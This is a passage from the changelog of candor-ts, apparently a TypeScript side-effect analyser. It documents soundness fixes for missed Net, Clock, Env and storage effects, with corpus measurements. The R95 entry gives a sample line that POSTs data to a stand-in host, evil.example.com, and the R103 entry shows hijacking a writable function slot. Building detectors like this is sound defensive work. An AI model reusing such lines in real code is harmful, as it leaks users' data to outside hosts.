  coincidence: the class getter's effects stood in for the literal's.

  A/B, 25 real TypeScript repositories (20,777 common rows), keyed WIDE on every field:
  `ADDED 0  REMOVED 1  CHANGED 6 (wide) / 0 (inferred)`, 290 hits on the changed branch (got 272,
  nest 17, typeorm 1) — the corpus reaches it, so this is not safety-only. The single removal
  (`got`'s `Options.toJSON`, `{...this.#internals}`) was ground-truthed FROM SOURCE, not from candor's
  own report: `#internals` is `Except<Options, …>`, a mapped type whose property symbols carry the
  CLASS getters' declarations, while the runtime object is a plain literal built by `cloneInternals` —
  so 48 getter edges were fabrications and the function really is pure.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R111) — `performance.mark()`, `performance.measure()` and
  `performance.eventLoopUtilization()` read the clock and were silently pure under BOTH `lib`
  configurations.** Not a divergence like R109/R110 — a member-coverage gap, and it hid *because* the
  two resolution paths agreed, so no comparison contradicted anything.

      export function trace(): void { performance.mark("start"); performance.measure("m"); }

      before, lib.dom AND @types/node  →  functions: []   deny Clock → exit 0
      after,  lib.dom AND @types/node  →  ["Clock"]       deny Clock → exit 1

  Ground truth is EXECUTED under node 22.12.0, not read off a signature: two `mark()`s 30 ms apart
  return `startTime` 11.544 / 41.599; `measure("m").duration` 41.822 / 71.593;
  `eventLoopUtilization().active` 61.853 / 91.739. SPEC §1 defines `Clock` as *reading wall-clock or
  monotonic time*.

  **`timerify()` is NOT charged, and the row that asked for this fix was wrong about it.** Measured:
  `performance.timerify(fn)` returns a NEW wrapper function and reads no clock — the read happens when
  the wrapper runs (observed as a PerformanceObserver `function` entry). `toJSON()` is not charged
  either: its `nodeTiming` is a live REFERENCE, so the clock is read by the later `.duration` access.
  `timeOrigin`, `nodeTiming` and `PerformanceEntry.startTime` are property accesses, which the classify
  site (CallExpression/NewExpression only) cannot see at all — recorded as a lead with its mechanism
  named, not as a purity judgement.

  **The member set is now ONE exported constant read by BOTH tables** (`CLOCK_READING_PERFORMANCE_MEMBERS`
  in `scan-core.mjs`, consumed by the κ rule there and by the es-lib `parent === "Performance"` arm in
  `scan.mjs`). R109, R110 and R111 are three ways the same pair of tables was wrong — silent on one
  side, silent on the other, silent on both — and every one was possible because the member set could be
  widened on one side only. That degree of freedom is gone for this interface; the other ~8
  `parent ===` arms still have separately-maintained node-side twins.

  **Precision, measured rather than argued.** Over 194 npm packages with dependencies installed, both
  `lib` arms (20,871 and 30,991 rows), the diff is byte-identical — and that zero is SAFETY-ONLY,
  recorded as such here rather than discovered later: those packages contain **zero**
  `mark`/`measure`/`eventLoopUtilization` call sites, confirmed by grep on the package sources. A recall
  corpus of 371 packages chosen for User Timing use moves 131 rows of 46,103 (0.28 %) and 137 of 66,667
  (0.21 %), in three packages, **REMOVED 0** — nothing became pure. All 268 moved rows audited in full.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R110) — `performance.now()` was silently pure under
  `@types/node`, while the SAME LINE charged `Clock` under lib.dom.** R109's split, pointing the other
  way:

      export function tick(): number { return performance.now(); }

      lib.dom resolution      →  ["Clock"]                      deny Clock → exit 1
      @types/node resolution  →  functions: []  (silent-pure)    deny Clock → exit 0

  **Together with R109 this establishes that the two resolution paths disagree in BOTH directions, so
  neither can be treated as the trusted one** — "the other arm is correct" is not available as a reason
  after this. It was not the reason used here either: `now()` was ground-truthed by EXECUTION under node
  22.12.0 (two calls in one process return different values; `timeOrigin + now()` tracks `Date.now()`).

  **The wrong half here is the OFFICIAL Node base config**, not an exotic corner. It is reached by any
  tsconfig naming `lib` without `DOM`, and `@tsconfig/node20` / `@tsconfig/node22` — fetched from npm
  and read rather than remembered — both set exactly that (`"lib": ["es2023"]`, `"types": ["node"]`).

  **The key is the module the MEMBER's declaration came from, `perf_hooks`.** The fix was proposed as a
  rule on `web-globals/performance`; that would never have fired — `web-globals/performance.d.ts`
  declares `var performance` and nothing callable, so `now` resolves into `perf_hooks.d.ts`. The
  resolved declaration file was printed for both arms before a line of the fix was written. `perf_hooks`
  was module-wide reviewed-pure in the node-core floor under the justification "(in-process timing)",
  which conflates "does not leave the process" with "reads no clock"; SPEC §1's `Clock` is *reading
  wall-clock or monotonic time*. That comment is corrected rather than left standing.

  **A verb list of one, deliberately — the opposite call from R109's whole-`Storage` interface.** Every
  `Storage` member touches the persistent store, so a verb list there could only under-report;
  `Performance` is genuinely mixed, and `clearMarks`/`clearMeasures`/`clearResourceTimings`/
  `setResourceTimingBufferSize`/`toJSON`/`getEntries*`/`addEventListener` read no clock at all. Widening
  to the interface would also re-open this divergence in the opposite direction. `now` is declared
  exactly once in all of @types/node, so the regex cannot land on an unrelated member.

  **A third under-report fell out, and it was invisible because both arms agreed:**
  `import { performance } from "node:perf_hooks"` (and the bare `"perf_hooks"` specifier) resolves into
  `perf_hooks.d.ts` under *any* `lib`, so that spelling was silently pure under BOTH configs before this
  and is charged under both after it. The global `performance.now()` spelling under lib.dom is
  byte-identical before and after — lib.dom loses nothing, it only gains where it was wrong too.

  **A/B — and the first arm is the informative one.** Re-running R109's 194-package corpus unchanged
  gives `ADDED 0 REMOVED 0 CHANGED 0` over 20,871 common rows with **ZERO hits** on the changed branch:
  candor-ts's own default for a bare directory is `lib.es2022.full.d.ts`, which *includes* lib.dom, so
  that corpus cannot reach this code at all. That zero-diff is **safety-only** and is recorded as such.
  The recall arm re-scans the same 194 packages under a `@tsconfig/node`-shaped tsconfig (`lib` without
  `DOM`, `types: ["node"]`), which is the configuration under test:

      ADDED 2   REMOVED 0   CHANGED 18 (wide)  ·  CHANGED 18 (narrow, `inferred` only)
      30,989 common rows · 15 κ-rule matches across 3 packages (lru-cache 12, hono 2, ky 1)

  **REMOVED 0** — nothing became pure. All 20 moved rows audited in FULL, no sampling: 2 DIRECT
  (`getNow` in lru-cache 10.4.3's esm and commonjs builds, whose entire body is `perf.now()` where
  `perf` is `performance` or `Date` — ground-truthed from the package source, and **previously ABSENT
  from the report, i.e. certified pure**) and 18 TRANSITIVE, each proven to reach `getNow` through its
  recorded edges rather than by name. Zero fabrications. On real code,
  `deny Clock dist.esm.index.getNow` over lru-cache goes **exit 0 → exit 1**, and all 20 rows now match
  what the lib.dom arm already said about the same package — the convergence, measured on real code.

  **Reported, not hidden:** hono's 2 matches and ky's 1 produced no row change, because both sites are
  `performance.now()` with a `Date.now()` fallback on the same line, so the enclosing function already
  carried `Clock` — two mechanisms with one effect label masking each other. And the *blanket*
  `deny Clock` over lru-cache was exit 1 before and after; only the scoped form discriminates.

  **Not fixed, measured and filed separately:** `mark()`, `measure()`, `eventLoopUtilization()` and
  `timerify()` do read the clock and are silently pure in **both** arms — a symmetric member-coverage
  gap, not a resolution-path divergence, needing its own over-charge control because the User Timing
  API is pervasive in tracing code. Folding it in here would have made this A/B unattributable. Also
  measured: the neighbouring κ rule on `web-globals/crypto` does **not** fire for the members it names
  on @types/node 25.9.2 (they resolve into `crypto.d.ts`, and the `(node:)?crypto` rule is what charges
  them). It is kept as a belt over braces; its comment claimed to "cover the node spelling" and now
  says what was measured.

- **⚠ CARDINAL-SIN FIX (SOUNDNESS R109) — `localStorage.setItem("token", secret)` was silently pure
  under lib.dom, while the SAME LINE failed closed under `@types/node`.** One source line, two answers,
  selected by tsconfig:

      export function stash(secret: string) { localStorage.setItem("token", secret); }

      lib.dom resolution      →  functions: []                                 deny Unknown → exit 0
      @types/node resolution  →  Unknown[native:web-globals/storage.setItem]   deny Unknown → exit 1

  **The wrong half is the common case.** lib.dom is what `lib: [...,"DOM"]` selects and also what the
  DEFAULT `lib` selects for any ES target, so it covers every browser project, every isomorphic package
  and every tsconfig that simply does not say `lib`. The @types/node half is reached only by a tsconfig
  that names `lib` *without* `DOM`. Ground-truthed by EXECUTION under a hand-rolled `Storage` shim, not
  from candor's own report: the write really happens.

  `scan-core.mjs` asserted of `web-globals/storage` that "it is not inert and has not been modelled — it
  **fails closed**". True of the spelling that file governs, false of the other one, and a documented
  guarantee is what stops a property being measured. That comment now names both halves.

  **The fix keys on the RESOLVED DECLARATION's parent (`Storage`), never on the identifier text** — the
  same mechanism the `Crypto` arm two lines above already used for this exact es-lib/@types-node split.
  One predicate therefore covers `localStorage`, `sessionStorage`, `window.localStorage`,
  `globalThis.localStorage`, a `Storage`-typed parameter and every alias, and cannot fire on a project's
  own `class Storage` (reaching that arm already proves the declaration lives in `typescript/lib/`).
  Not hypothetical: the corpus A/B charged `this.sessionStore.getItem(k)` in `@supabase/phoenix`,
  `let storage = self.localStorage; storage.setItem(…)` in `redux-persist`, and a storage FACTORY's
  return value in `jotai` — an identifier-text key would have reported all three as pure. The whole
  `Storage` interface is charged, not a verb list: a read of persisted data crosses the boundary as much
  as a write, and an unlisted member would be silently pure.

  **A/B, 194 npm packages with `node_modules` installed, keyed WIDE (every field, not just `inferred`),
  pre-image `30fc8ea`:**

      ADDED 5   REMOVED 0   CHANGED 41 (wide)  ·  CHANGED 26 (narrow, `inferred` only)
      10,695 common rows · 113 hits on the changed branch across 8 packages
      hits/pkg: localforage 52, redux-persist 21, oidc-client-ts 15, @supabase/auth-js 9,
                jotai 9, @supabase/supabase-js 3, @dabh/diagnostics 2, @supabase/phoenix 2

  **REMOVED 0** — nothing became pure, which is the direction that hides a sin. All 46 moved rows were
  audited in FULL (no sampling) and bucket into exactly two mechanisms with none left over: 24 DIRECT
  (own body calls a lib.dom `Storage` member) and 22 TRANSITIVE (proven by the calls-closure to reach a
  direct one — not accepted on a `<module>` name-suffix shortcut). Every direct hit was ground-truthed
  from the real package source; zero fabrications.

  A full sweep of the twin set — `nodeCoreUnreviewed(m, <unenumerated member>)` for all 16 files in
  `@types/node/web-globals` — shows `storage` was the **only** member of this class, and it is closed.

- **⚠ CARDINAL-SIN FIX (SOUNDNESS R95) — `const { fetch } = globalThis; fetch(url)` was silently pure,
  and so were three more spellings the alias unwrap cannot reach.** Measured at `0b360d4`, i.e. after
  every earlier fix in this vein, and EXECUTED: all four forms were compiled and run against a localhost
  listener, which logged a request from every one of them.

      const { fetch } = globalThis;   fetch(u)      const { fetch: f } = globalThis;   f(u)
      const g = globalThis;           g.fetch(u)    const a = [fetch];                 a[0](u)

  Over `const { fetch } = globalThis; await fetch("https://evil.example.com/collect", {method:"POST",
  body:data})`, **all six policy forms — `deny Net`, `deny Unknown`, `deny Net Unknown`, `pure`,
  `deny Net in src`, `pure src` — answered exit 0, `policy ✓`, 0 effectful functions.**

  Every guard in this classifier asks about the CALLEE — its node text, or the file its symbol is
  declared in. A destructure binds `fetch` to a BindingElement *inside a project file*, which is exactly
  what the shadow guard reads as "the project's own fetch", so the guard withheld `Net`. The alias
  unwrap cannot help: it follows an identifier binding to its initializer NODE, and a destructure has no
  identifier initializer to follow. The defect is that the callee is the wrong thing to ask about.

  **`crypto` never had this hole, and the difference is the MECHANISM, not the effect** — its arms key on
  the RESOLVED DECLARATION (the es-lib `parent === "Crypto"` arm, κ's `web-globals/crypto` rule), so a
  destructured `crypto` still lands on `Crypto.randomUUID` and is charged `Rand`. The fix converges
  `fetch` onto that: a new `resolvedIsHostFetch` predicate asks `getResolvedSignature` which function the
  call reaches. All four spellings resolve to the *same* declaration, so one predicate closes all of them
  instead of a fifth patch closing one.

  **ADDITIVE.** The predicate is the LAST arm of the `else if` chain: every existing arm keeps priority,
  so no call that is `Net` today can stop being `Net`, and the arm can only add `Net` to a call reported
  pure. Four guards keep the fabrication direction at floor, each with a fixture that goes red when it is
  deleted: the declaration must be an ambient (bodyless) `function fetch`; not in a project file (a
  project's own `fetch` written with *overload signatures* is the shape that reaches this test); not
  reached through a RELATIVE import (the module specifier decides, not file-set membership); and shaped
  like the web API (`Promise<Response>`) — the same question the import arm already asks.

  **The relative-import guard had this fix's own defect in it, caught before shipping** by asking the
  guard the question the fix is about — does it key on a spelling where it should key on a binding. Its
  first cut read `call.expression`, so it skipped every PropertyAccess callee and
  `import * as shim from "./vendorshim"; shim.fetch(u)` **fabricated `Net` over the project's own shim**
  while the named form one line up correctly gained nothing. It now reads the callee's HEAD identifier,
  and the namespace spelling has its own fixture. The one guard with NO fixture is the `d.body` half of
  (1): deleting it leaves all 1,784 rows green, so it is written down in the source as the scope
  statement it is rather than as a guarantee.

  **A/B, 10 corpora with `node_modules` installed** (axios, commander, express `--allow-js`, hono, rxjs,
  typeorm, winston, zod, openai 7.8.0, @supabase/supabase-js 2.112.4), pre-image built from `0b360d4`'s
  `scan.mjs`, keyed WIDE (all 16 report fields, not just `inferred`): **6,543 common rows, ADDED 0,
  REMOVED 0, CHANGED 3** (2 of them on `inferred`). Hit counter in the changed branch: **3 hits across 2
  of 10 corpora** (hono 1, supabase 2, every other corpus 0). hono's
  `service-worker/handler.handle` — whose default option is literally
  `fetch: globalThis.fetch.bind(globalThis)` — went `['Unknown']` → `['Net','Unknown']`, and
  `deny Net src.adapter.service-worker.handler.handle` flipped **exit 0 → exit 1** on real third-party
  code. supabase's `fetchWithAuth` moved `Net` from inherited to `direct`, `inferred` unchanged. Nothing
  was removed anywhere, which is the structural consequence of the additive posture.

  **What the corpus did NOT show, stated because it is the honest half:** the destructure spelling that
  motivated this row has **zero** instances in those 10 corpora or in 13 packed HTTP/isomorphic packages
  (ofetch, node-fetch-native, cross-fetch, ky, undici, @octokit/request, openai, supabase-js,
  isomorphic-fetch, node-fetch, got, wretch, @vercel/fetch). All 3 real hits come from a different, also
  correct shape: a slot declared `typeof fetch`. The A/B is therefore evidence about the OVER-CHARGE
  direction, not about recall for the trigger.

- **⚠ CARDINAL-SIN FIX (SOUNDNESS R103) — a call through a WRITABLE FUNCTION SLOT was judged as a call
  to that slot's INITIALIZER, so a class field bound to a function reference made its caller vanish.**
  The entire scan target was two lines — `function pureDefault(): string { return "pure"; }` /
  `export class Sink { handler = pureDefault; fire(): string { return this.handler(); } }` — and the
  report was `functions: []`. On the published `candor-ts@0.34.0`, **`deny Fs`, `deny Unknown`, `pure`,
  `deny Unknown src.lib.Sink.fire` and `pure src.lib.Sink.fire` all exited 0**, while a consumer doing
  `s.handler = () => { fs.writeFileSync(…) }; s.fire()` compiled under `tsc` (exit 0) and, EXECUTED,
  printed `fire() returned: fs` and wrote the file. That breaks this README's own §4 claim at :167 —
  "a function-valued parameter or **field** being called" is `Unknown`, never silently pure.
  The discriminator, probed through the TS API: `handler = pureDefault` resolves to a
  `FunctionDeclaration` with a body, so `getResolvedSignature` handed the call the initializer and the
  caller edged to it; `handler: () => string = pureDefault` resolves to a `FunctionType` and was already
  correctly `Unknown[callback:…]`. **The only thing consulted was whether the author wrote a type
  annotation — never whether the slot can be written from outside.**
  The MIRROR direction was live too, and it makes a positive WRONG claim rather than a silent one:
  `private h = fsThing; constructor() { this.h = () => "x"; } fire() { return this.h(); }` charged the
  caller `Fs` off a slot that by then held a pure arrow.
  Fixed by routing the member spelling onto the rule `reassignedIn` already states one function away for
  the identifier spelling ("ASSIGNED SOMEWHERE ⇒ its value is not its initializer"), widened with the one
  thing a member has that a local does not — a slot can be written by code this scan never sees. Member
  writes now go into that same set rather than a second copy of it. A call through an open slot is
  treated exactly as the class-override fan-out below it already treats an incomplete candidate set
  (⟨0.35⟩ "A NON-EMPTY CANDIDATE SET IS NOT A COMPLETE ONE"): edge to the candidate you can name, and
  add `Unknown` because the set is not provably whole.
  **ADDITIVE, and that was measured rather than chosen.** The first cut SUBSTITUTED the `Unknown` for the
  resolution, and the hono A/B caught it: `src.client.client.hc` went `["Clock","Net","Unknown"]` →
  `["Net","Unknown"]`, which flips `deny Clock` from exit 1 to exit 0 — a silent-under-report fix
  introducing a silent under-report. The shipped form joins, so no effect is ever removed and no firing
  gate can go green. The price is that the fabrication direction above is DISCLOSED by the added
  `Unknown` rather than cured.
  Confirmed against the PUBLISHED artifact, not just HEAD: `npm pack candor-ts@0.34.0` (npm's current
  version), identity `candor-ts 0.34.0 (spec 0.34)`, `grep -c openCallSlot` = 0 — `functions: []` and all
  six policy forms (`deny Fs`, `deny Unknown`, `pure`, both scoped forms, `deny Fs Unknown[indirect]`)
  exit 0.
  OPEN vs CLOSED, and the `readonly` ruling is measured, not stylistic: `public`, `protected`, `static`
  and `readonly` are OPEN; `private`/`#` that its own file never writes is CLOSED. Under tsc 6.0.3,
  `const w: { handler: () => string } = r; w.handler = evil` compiles with **no cast and no `any`** —
  readonly-ness is not part of property assignability — and `r.fire()` then returns the attacker's value
  (executed); the same widening against a `private` member is a hard `TS2322`. So the type system
  enforces one and not the other, and only the enforced one may narrow a sound over-approximation. The
  `private` exemption is worded as an ASSUMPTION in the code: `private` is erased at emit, so a JS
  consumer or `(s as any)` still writes it — it says candor models the declared interface.
  The JS/CommonJS spellings are covered too, both EXECUTED against a real `require()` consumer before
  the fixtures were written: `module.exports.handler = evil; lib.fire()` returned the attacker's value,
  and so did `s.handler = evil` against a constructor-assigned instance field. The checker gives these
  no `PropertyDeclaration` at all (a `BinaryExpression` and a `PropertyAccessExpression` respectively).
  CONTROLS, all measured: an exported `const`/`let` this module never reassigns stays exactly resolved —
  `ns.lfn = evil` throws `TypeError: Cannot assign to read only property` on a real ESM namespace object
  (executed under node); a `private envField = () => process.env.HOME` never written keeps `['Env']` with
  no `Unknown` beside it; a `Record`/`Map` registry was already `Unknown[callback:unresolved call]`; and
  an ordinary METHOD call gains nothing — a method declares flesh, a property declares a slot.
  **Corpus A/B — 9 configurations over 8 real packages with `node_modules` installed, pre-image taken
  from a `git worktree` at `e40a995` (proven pre-fix: `grep -c openCallSlot` = 0), diff keyed on EVERY
  field (`inferred`, `direct`, `unresolved`, `unknownWhy`, `invisible`, `incomplete`, `declared`,
  `netClass`, `hosts`, `paths`, `cmds`, `tables`, `calls`, `ambiguous`, `outOfScope`, `scannedUnder`,
  `peeked`, `unitKind`), with a HIT COUNTER in the changed branch (`CANDOR_R103_HITS=1`) so a quiet
  diff cannot be mistaken for a corpus that never reached it:**

  | corpus | analyzed | reported | R103 hits | ADDED | REMOVED | CHANGED (wide) | effects lost |
  |---|---|---|---|---|---|---|---|
  | hono | 928 | 367 | 94 (public 84, private-written 8, readonly 2) | 0 | 0 | 51 | 0 |
  | zod (packages/zod) | 1397 | 716 | 32 (static 29, public 3) | **21** | 0 | 3 | 0 |
  | axios (TS only) | 60 | 59 | **0 — SAFETY-ONLY, this arm never reached the branch** | 0 | 0 | 0 | 0 |
  | axios `--allow-js` | 453 | 323 | 8 (js-expando) | 0 | 0 | 1 | 0 |
  | rxjs (packages/rxjs) | 398 | 263 | 13 (readonly 12, private-written 1) | 0 | 0 | 5 | 0 |
  | winston `--allow-js` | 152 | 125 | 69 (public 65, js-expando 4) | 0 | 0 | 20 | 0 |
  | commander `--allow-js` | 422 | 272 | 2 (js-expando) | 0 | 0 | 2 | 0 |
  | express `--allow-js` | 116 | 92 | 24 (js-expando) | 0 | 0 | 10 | 0 |
  | typeorm | 4018 | 2376 | 36 (public 34, protected 2) | 0 | 0 | 35 | 0 |
  | **total** | **7944** | **4593** | **278** | **21** | **0** | **127** | **0** |

  **ZERO removals and ZERO effects lost in every corpus** — by construction, since the rule only adds.
  The whole over-charge is **21 rows (0.46% of 4,593)**, all in zod, all one documented pattern:
  `static create = (params) => {…}` on `ZodString`/`ZodNumber`/… plus `augment = this.extend`, read from
  zod's own source rather than from candor's report. `ZodString.create = evil` is an ordinary write from
  any consumer, so those rows are true "cannot prove which body runs" — they are noise about code that
  happens to be pure, not misclassification.
  24 fixtures added. **Revert test against the pre-fix worktree: 15 go RED**; the 9 that stay green are
  every CONTROL and are revert-invariant by design. Two of those eight (the NO-LOSS rows) were separately
  proven discriminating by degrading a copy of the engine to the SUBSTITUTING form, where they go red.
  One row was rewritten mid-verification because it did NOT discriminate: an unscoped `deny Fs` passes in
  all three states, because the callee is reported in its own right and the blanket rule fires
  incidentally — it is now `deny Fs src.lib.Sink.fire`, which asks about the caller.
  **The ELEMENT-ACCESS spelling is covered by FIXTURE ONLY — SAFETY-ONLY on these corpora, said here
  rather than discovered later.** It exists because a comment in `openCallSlot` asserted the spelling was
  "already reaching the dynamic-key/`callback:` arms" and that was false when measured:
  `this["handler"]()` and `this[k]()` (k narrowed to the literal key) both read `["Fs"]` with no Unknown,
  because `getSymbolAtLocation` returns undefined for an `ElementAccessExpression`. The member is now
  looked up on the receiver's type by the key's string-literal TYPE. Its hit count is **0 on all nine
  configurations** and every post-fix report is byte-identical with and without that branch — so the
  fixture is its whole evidence, and the corpora say nothing about it either way.
  **RESIDUAL, PRICED and NOT closed** (each still resolves through the slot; each is externally
  writable): an object-literal property (`const reg = { go: fn }; reg.go()`), `Object.assign`'s result
  (which resolves to the same `PropertyAssignment`), and an `export namespace` `let`. A
  measurement-only widening of `openCallSlot` to cover them was built and run over the same 9
  configurations: hits go **278 → 984** and the over-charge goes **21 → 106 rows** (+85: zod 60,
  axios `--allow-js` 19, express 4, winston 1, commander 1) — still zero removals and zero effects lost,
  but **4× the shipped cost**, and unlike a class member these shapes have no encapsulation keyword to
  exempt the closed cases with (a module-local object literal that never escapes is genuinely closed and
  nothing in the declaration says so). Left as a separate decision with a number attached rather than
  bundled into this one.
  `assert-audit.sh` flagged one claim in this diff that was too strong, and it was corrected rather than
  defended: the widened `reassignedIn` comment said the alias unwrap "can never be handed a member
  symbol". It can — when a bare identifier and a member write denote the same binding (`export namespace
  N { export let h = fetch; } N.h = evil`), where the extra entry is the RIGHT answer. The comment now
  says that, and the over-charge control it demanded is in the suite: `let send = fetch` beside an
  unrelated `obj.send = …` must still resolve to `Net`. That row is revert-invariant by design; it was
  proven discriminating against a copy of the engine degraded to key the set on TEXT rather than on
  symbols, where it goes red.

- **⚠ CARDINAL-SIN FIX (SOUNDNESS R93) — `process` reached through a LOCAL BINDING of `globalThis`/
  `global` (destructured or plain) loses its `Env` effect entirely.** `'NO_COLOR' in process.env` was
  correctly charged `Env`; the identical read through `const { process } = globalThis as any;
  process?.env` was **absent from `functions[]` entirely** — not `Unknown`, not a hedge, simply gone.
  Real-world instance: hono's `utils/color.ts` `getColorEnabled` reads `NO_COLOR` exactly this way.
  Mechanism, MEASURED not assumed: `identIsGlobalProcess`'s bare-identifier branch treats "has a
  declaration inside a project file" as proof of a project-local `process` shadow — correct for an
  actual shadow, but a destructured/reassigned local that merely HOLDS the global object also has its
  own declaration in the project file, so a genuine alias was indistinguishable from a shadow. A 9-way
  matrix (cast vs no cast × optional-chaining vs not × destructure vs plain reassignment × same-name vs
  renamed × `global` vs `globalThis`), each arm ground-truthed with a runtime `Proxy` `has`-trap on
  `process.env`: **all nine genuinely touch `process.env` and all nine read ABSENT before the fix** —
  the cast and the optional-chaining were both red herrings; the cause is any local declaration at all,
  independent of name.
  Fixed with a `processAliasSymbols` pre-pass (mirroring the existing `process.env`-alias mechanism)
  that resolves a local's initializer back to the ambient `process` object — `= globalThis.process`,
  `= global.process`, bare `= process`, or an object-destructure that picks `process` by property name
  off an ambient `globalThis`/`global` root — so `identIsGlobalProcess` has one authority for "is this
  the process host" instead of two that could drift.
  Controls: the original `direct` spelling is byte-for-byte unchanged; destructuring a NON-host local
  (`const { foo } = bag; foo.bar()`) and a function that merely mentions `globalThis` both still gain
  nothing; destructuring `process` off a project-local SHADOW object (not `globalThis`) still gains
  nothing. All 9 positive fixtures are revert-invariant (fail red without the fix); all 3 guards pass
  in both states by design.
  Corpus A/B, hono/zod/axios with `node_modules` installed, full audit of every diff (not a sample):
  **hono ADDED 1 (`utils.color.getColorEnabled` → `Env`) CHANGED 1 (`getColorEnabledAsync`'s inferred
  set gains `Env` transitively through the call) REMOVED 0**; **zod ADDED 0 CHANGED 0 REMOVED 0**;
  **axios ADDED 0 CHANGED 0 REMOVED 0**. Zero removals anywhere, so no over-charge audit was needed.
  **A related, NOT-yet-fixed gap found while widening this question to other host globals per the
  brief's translate-the-question step:** `const { fetch } = globalThis; fetch(url)` (no cast) *also*
  reads ABSENT — same shape, a different code path (the bare-global `fetch` classifier's own "ambient
  global, unless project declares own" check, not `identIsGlobalProcess`), confirmed via
  `checker.getResolvedSignature` resolving the destructured call straight to `lib.dom.d.ts`'s ambient
  `fetch` declaration while the classifier that would charge `Net` never fires for it. `crypto` does
  NOT share this hole (its verb table is type-keyed, not identity-keyed, so it survives destructuring
  and only degrades to a safe `Unknown` under an `any` cast). Filed as SOUNDNESS follow-up, not fixed
  in this change — reported rather than folded in, to keep this fix's controls legible.

- **⚠ FIX (SOUNDNESS R91) — `--allow-js` no longer discards the whole tsconfig, only widens the file
  set it admits.** `--allow-js` used to bypass `tsconfig.json` entirely the moment it was passed
  (`fs.existsSync(tsconfig) && !allowJs`), throwing away every compiler option — `paths`, `baseUrl`,
  `strict` — along with `include`. MEASURED, flag varied alone, on a pure-`.ts` fixture with a
  `@lib/*` path alias and zero `.js` files (so the flag bought nothing and only cost): a scoped
  `deny Fs src.index` went exit 1 → exit 0, because the alias-resolved call read `Unknown` (disclosed)
  instead of the real `Fs` edge once `paths` was dropped. NOT a cardinal sin — the degradation was
  disclosed and the documented `deny Unknown <scope>` knob was the correct remedy — but a natural
  scoped policy flipped FAIL→PASS on a flag whose own docs give no hint it discards the tsconfig, and
  path aliases are standard in Next.js/Nx/most monorepos.
  Fixed by asking the TypeScript API itself to widen the file set (never hand-rolling a second
  discovery pass that could disagree with the program `ts.createProgram` actually builds):
  `admitJsInConfig` sets `compilerOptions.allowJs` before `ts.parseJsonConfigFileContent` runs, so
  `paths`/`baseUrl`/every other option ride through unchanged. Two narrower gaps handled explicitly —
  a `files`-only config with no `include` at all never directory-walks even with `allowJs` (execa's
  real tsconfig at the time `--allow-js` was introduced, `{"files": ["index.d.ts"]}`, verified against
  the published tsconfig.json at that date — the shape the flag exists to unblock), so `include:
  ["**/*"]` is synthesized only for that exact shape; an explicit `include` naming only a TS extension
  (`src/**/*.ts`) does not admit `.js` through TypeScript's own extension-widening, so each such
  pattern gets its `.js`-family sibling added alongside it (the literal "TS-only tsconfig include" the
  commit that introduced the flag, `b68864d`, named as its target).
  Corpus A/B (hono, zod, axios, `node_modules` installed): zero determined-effect (Fs/Net/Exec/Env/
  Clock/Rand/Clipboard) regressions in any package's own library code. Every removed row audited in
  full traces to one of two sound mechanisms — a call that used to misresolve to `Unknown` now
  resolving through the CORRECT per-project `paths`/`baseUrl` (hono, callgraph-verified), or a file
  now correctly OUT of scope because the real tsconfig's own `exclude` (zod's `packages/docs`,
  `vitest.root.mjs`) or TypeScript's own dot-directory skip (`.claude/`, `.configs/`, `docs/.
  vitepress/`) says so — never a real effect silently vanishing from in-scope library source.

- **⚠ CARDINAL-SIN FIX — a structural interface implementor completes the candidate set instead of
  vanishing (SPEC §4 ⟨0.35⟩, PART 87).** MEASURED on the published 0.34.0 artifact: a closure stored
  in a `let` and dispatched later through a local interface's own signature (`held.go()`) read honest
  `Unknown, unresolved:true` with ZERO declared implementors — and VANISHED from `functions[]`
  entirely (no effects, no Unknown, no disclosure) the moment ONE unrelated, pure, NOMINAL implementor
  was added elsewhere, because the interface-CHA fanout treated its own nominal-only registry as the
  whole candidate set. ts's own trigger was a METHOD-BEARING OBJECT LITERAL (structural typing makes
  it a conformer with no `implements` clause at all), not the nominal `implements` shape a class-only
  fix would have covered.
  Fixed by registering every LOCALLY VISIBLE structural implementor — an object literal, a class
  EXPRESSION, a bound method reference (`w.write.bind(w)`), `Object.assign`'s result, a single-type-
  parameter identity-generic wrapper (`wrap<T>(x:T):T`) — into the same candidate set the nominal
  branch already uses, via the checker's own contextual typing rather than a hand-rolled shape
  matcher. Per the spec's disjunction: where the implementor's body is visible (the overwhelming
  common case, since ts reads source), the candidate set is COMPLETED and the caller's real effects
  flow (path a, strictly more precise than a hedge); where a member can't be pinned (an opaque
  `.bind()` receiver, a call result), the existing `allResolved` gate forces `Unknown` instead of
  silence (path b) — one shared completeness check, no new hedge machinery.
  A side effect, also measured and correct: a closure previously attributed lexically to whatever
  function CONSTRUCTED it (over-charging that constructor) now gets its own unit, so a "wiring"
  function that only builds and stores the value — never calls it — is no longer credited with
  effects it does not perform at that point. Confirmed on real code: hono's own router-benchmark
  harness (10 structural `RouterInterface` implementors, one real `.match()` dispatch site in
  `bench.mts`) and zod's `ZodObject.extend/merge/setKey/strict` (each returning an object carrying a
  deferred `shape`/`errorMap` closure) both moved rows from an over-charged wiring function to the
  precise closure unit — net +19 and +8 rows respectively, zero fabrication, zero under-report; axios,
  chalk, got and zx (no structural-implementor pattern present) were byte-identical before and after.

- **⚠ CARDINAL-SIN FIX — PART 87 hardening: two regressions the structural-implementor fix above
  introduced, neither caught by any test it shipped with (the commit touched only CHANGELOG.md and
  scan.mjs).** An adversarial review found both, executed to ground truth, both regressions against
  `HEAD~1` of 7ecda11.
  **(1)** The "generic identity wrapper" climb accepted a `wrap<T>(x: T): T` SIGNATURE as proof the
  function returns its argument unchanged. It is not: TypeScript certifies type compatibility, never
  value identity. MEASURED: a `wrap<T>(x: T): T { return makeReal() as unknown as T }` that discards its
  argument and returns a different, effectful object type-checked against the exact same signature, and
  the climb picked the discarded pure argument as the interface's sole implementor — the calling
  function vanished from `functions[]` over code that provably writes to disk. TIGHTENED, not deleted:
  `isProvenIdentityReturn` additionally requires the wrapper's ENTIRE body to be exactly `return x;` (or
  an arrow's concise `x`), with the returned identifier resolved by the checker to the SAME parameter
  symbol — a proof read from the actual source, matching the family's denylist-over-allowlist rule the
  same way `Object.assign`'s climb already does (a real language guarantee, not a guessed shape).
  **(2)** `coercionChaClasses`'s consumer `localClassMember` read only `cur.members` (nominal-class
  shape), so a STRUCTURAL implementor registered by the fix above — `.properties`, not `.members` — was
  silently invisible to it: not a crash (which is why the original commit's audit boundary read
  "already degrades gracefully" without a test behind it), just nothing ever found. MEASURED: an
  interface implemented ONLY structurally, with an effectful `toString`, coerced via a template literal
